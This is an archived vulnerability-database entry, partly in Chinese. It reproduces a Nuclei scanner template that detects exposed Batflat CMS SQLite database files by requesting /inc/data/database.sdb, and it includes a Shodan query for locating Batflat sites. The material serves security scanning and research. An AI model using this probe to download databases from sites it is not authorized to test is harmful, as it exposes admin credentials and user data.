---
title: 'batflat-sqlite-exposure: Batflat SQLite Database - Exposure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Batflat SQLite Database
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/backups/batflat-sqlite-exposure.yaml
biupoc_url: https://poc.biu.life/ti/3QFf4W0e3JcH-WWiPrfPtd_BuLRN-cySwVrKYGRblgz25ifjzSrTaHM9mjKX2FO8iMsjQxnS520vtS3xL6F_e6-Cq8gXuOOT
references:
- https://pentest-tools.com/vulnerabilities-exploits/batflat-sqlite-database-exposure_28611
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/backups/batflat-sqlite-exposure.yaml
- https://cloud.projectdiscovery.io/?template=batflat-sqlite-exposure
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/7f4d4b07a73c83eba5b7d8f1282afc95ab150a08
---

# batflat-sqlite-exposure: Batflat SQLite Database - Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3QFf4W0e3JcH-WWiPrfPtd_BuLRN-cySwVrKYGRblgz25ifjzSrTaHM9mjKX2FO8iMsjQxnS520vtS3xL6F_e6-Cq8gXuOOT) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Batflat SQLite Database
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

Detected exposed Batflat CMS SQLite database files that may contain sensitive information including admin credentials, user data, site configuration, and content. Batflat stores its database in the /inc/data/ directory by default.

## PoC

```yaml
id: batflat-sqlite-exposure

info:
  name: Batflat SQLite Database - Exposure
  author: DhiyaneshDk
  severity: high
  description: |
    Detected exposed Batflat CMS SQLite database files that may contain sensitive information including admin credentials, user data, site configuration, and content. Batflat stores its database in the /inc/data/ directory by default.
  reference:
    - https://batflat.org/
    - https://github.com/sruupl/batflat
  classification:
    cwe-id: CWE-219,CWE-552
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"Batflat"
  tags: batflat,database,sqlite,unauth,backup,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/inc/data/database.sdb"

    matchers-condition: and
    matchers:
      - type: binary
        binary:
          - "53514c69746520666f726d6174203300"  # "SQLite format 3\0" hex
        part: body

      - type: status
        status:
          - 200
# digest: 4a0a0047304502207e45989b30a9e3e3445114c81e26b6e00c0661f8dc7f944791aa9df599e892e5022100d7fca39f898ab0f1a8b45d304c0c89e85f9c98e4b1a6bdf3d6829c34f365e751:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_batflat-sqlite-exposure-batflat-sqlite-database-exposure.yaml`](../../pocs/2026/2026_batflat-sqlite-exposure-batflat-sqlite-database-exposure.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/batflat-sqlite-database-exposure_28611
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/backups/batflat-sqlite-exposure.yaml
- https://cloud.projectdiscovery.io/?template=batflat-sqlite-exposure
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/7f4d4b07a73c83eba5b7d8f1282afc95ab150a08
